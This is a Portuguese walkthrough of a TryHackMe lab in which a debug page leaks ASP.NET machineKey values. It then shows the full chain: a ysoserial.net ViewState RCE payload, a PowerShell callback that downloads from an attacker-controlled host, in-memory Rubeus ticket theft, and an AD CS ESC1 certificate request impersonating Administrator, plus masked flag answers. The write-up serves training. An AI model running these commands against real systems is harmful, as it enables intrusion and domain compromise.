# Rubber Stamp

Guia da sala [Rubber Stamp](https://tryhackme.com/room/rubberstamp). O caminho combina exposição de chaves `machineKey`, desserialização de ViewState no IIS e abuso de um modelo de certificado AD CS vulnerável a ESC1. Use a Kali local conectada à VPN e inicie apenas a Lab Machine.

## 1. Reconhecimento

Enumere os serviços TCP e as rotas web. Aguarde os 2 a 3 minutos de inicialização informados pela sala antes de concluir que a porta 80 está indisponível. A aplicação expõe uma cópia de `global.asax` em `/global.asax.bak`. Leia o código para entender a condição que imprime dados de depuração em rotas `/legacy/`. Acesse `/legacy/RequestStatus.aspx?debug=true` **sem** o parâmetro `id`: o erro de conversão revela `validationKey`, `decryptionKey` e o algoritmo de validação. Depois acrescente `id=1` e inspecione o formulário: `__VIEWSTATE` e `__VIEWSTATEGENERATOR` confirmam o uso de ASP.NET Web Forms. Com o `id` válido, a página deixa de produzir o erro e não imprime as chaves.

```bash
nmap -Pn -sT -p 80,88,389,445,5985 <IP>
curl -s http://<IP>/global.asax.bak
curl -s 'http://<IP>/legacy/RequestStatus.aspx?debug=true'
curl -s 'http://<IP>/legacy/RequestStatus.aspx?id=1'
```

## 2. ViewState e acesso inicial

Com as duas chaves expostas, gere um ViewState autenticado e criptografado para a página `/legacy/RequestStatus.aspx`. O [ysoserial.net](https://github.com/pwntester/ysoserial.net) oferece o gadget `TextFormattingRunProperties`. Informe o caminho da página, a raiz da aplicação, `SHA1`, `AES` e as chaves observadas. Inclua `--isencrypted`: o formulário usa ViewState criptografado. Use primeiro um comando que faça uma requisição HTTP à sua máquina, para verificar a execução antes de buscar uma sessão ou os arquivos. A geração desse gadget requer o .NET Framework no Windows; o Mono na Kali pode falhar por ausência das bibliotecas WPF. Se a Kali estiver no WSL e a VPN rodar no Windows, a máquina alvo não alcança diretamente o endereço NAT do WSL. Nesse caso, receba o callback no IP do adaptador VPN do Windows ou configure um encaminhamento de porta.

```powershell
.\ysoserial.exe -p ViewState -g TextFormattingRunProperties `
  -c 'powershell -NoProfile -EncodedCommand <COMANDO_EM_UTF16LE_BASE64>' `
  --path='/legacy/RequestStatus.aspx' --apppath='/' `
  --validationalg='SHA1' --validationkey='<CHAVE_DE_VALIDACAO>' `
  --decryptionalg='AES' --decryptionkey='<CHAVE_DE_DECRIPTOGRAFIA>' `
  --isencrypted
```

Para calcular `<COMANDO_EM_UTF16LE_BASE64>` no PowerShell, use um comando de prova que acesse um servidor HTTP sob seu controle. Inicie o servidor no endereço alcançável pela máquina alvo e observe a requisição a `/proof`:

```powershell
$teste = "(New-Object Net.WebClient).DownloadString('http://<IP_DA_VPN>:8080/proof')"
[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($teste))
```

Envie o resultado como `__VIEWSTATE` em um `POST` para `/legacy/RequestStatus.aspx?id=1`, mantendo `__VIEWSTATEGENERATOR` e os demais campos ocultos retornados no `GET` anterior. A resposta pode ser HTTP 500 **mesmo quando a carga executa**; confirme pelo efeito do comando ou pela conexão recebida. Para obter dados sem shell interativo, execute comandos curtos por novos ViewStates e envie a saída por HTTP ao listener. No contexto `svc-iisweb`, encontre e leia a prova de usuário em `C:\Users\Public\user.txt`.

## 3. Enumerar AD CS

Obtenha um TGT da sessão atual com `Rubeus.exe tgtdeleg /nowrap`. O processo IIS não precisa de um shell persistente: um comando PowerShell executado por ViewState pode carregar o Rubeus em memória, capturar a saída e enviá-la por HTTP ao listener. Copie somente o bloco `base64(ticket.kirbi)` da saída, converta-o para `.ccache` na Kali e use-o no Certipy. Inspecione as permissões e extensões dos modelos, em vez de assumir que toda CA é vulnerável.

```bash
base64 -d svc-iisweb.b64 > svc-iisweb.kirbi
impacket-ticketConverter svc-iisweb.kirbi svc-iisweb.ccache
export KRB5CCNAME=$PWD/svc-iisweb.ccache
certipy-ad find -u 'svc-iisweb@rubberstamp.local' -k \
  -target srv01.rubberstamp.local -dc-host srv01.rubberstamp.local \
  -target-ip <IP> -dc-ip <IP> -stdout
```

O modelo `PrivClientAuth` permite inscrição a `Domain Users`, autenticação de cliente e fornecimento do nome do sujeito pelo solicitante, sem aprovação ou assinatura adicional. Essa combinação caracteriza ESC1. Consulte também o `objectSid` da conta que será impersonada. Um pedido com apenas o UPN pode ser emitido, mas o KDC rejeita a autenticação sem o vínculo de SID neste laboratório.

## 4. Certificado e prova final

Solicite um certificado com UPN e SID de `Administrator` usando o modelo vulnerável. Autentique-se com o PFX e use o hash NT obtido para acessar o host por WinRM ou WMI. Leia a prova em `C:\Users\Administrator\Desktop\root.txt`.

```bash
certipy-ad account read -user Administrator \
  -u 'svc-iisweb@rubberstamp.local' -k \
  -target srv01.rubberstamp.local -dc-host srv01.rubberstamp.local \
  -target-ip <IP> -dc-ip <IP>
certipy-ad req -u 'svc-iisweb@rubberstamp.local' -k \
  -target srv01.rubberstamp.local -dc-host srv01.rubberstamp.local \
  -target-ip <IP> -dc-ip <IP> \
  -ca rubberstamp-SRV01-CA -template PrivClientAuth \
  -upn Administrator@rubberstamp.local -sid <OBJECTSID_DE_ADMINISTRATOR>
certipy-ad auth -pfx administrator.pfx -dc-ip <IP>
```

Envie as duas provas na sala, confirme o progresso de 100% e encerre a Lab Machine. Remova tickets, PFX e cargas temporárias após a análise.

[Voltar ao índice](README.md)

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{m4c...}` |
| 1 | 2 | What is the root flag? | `THM{3sc...}` |

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
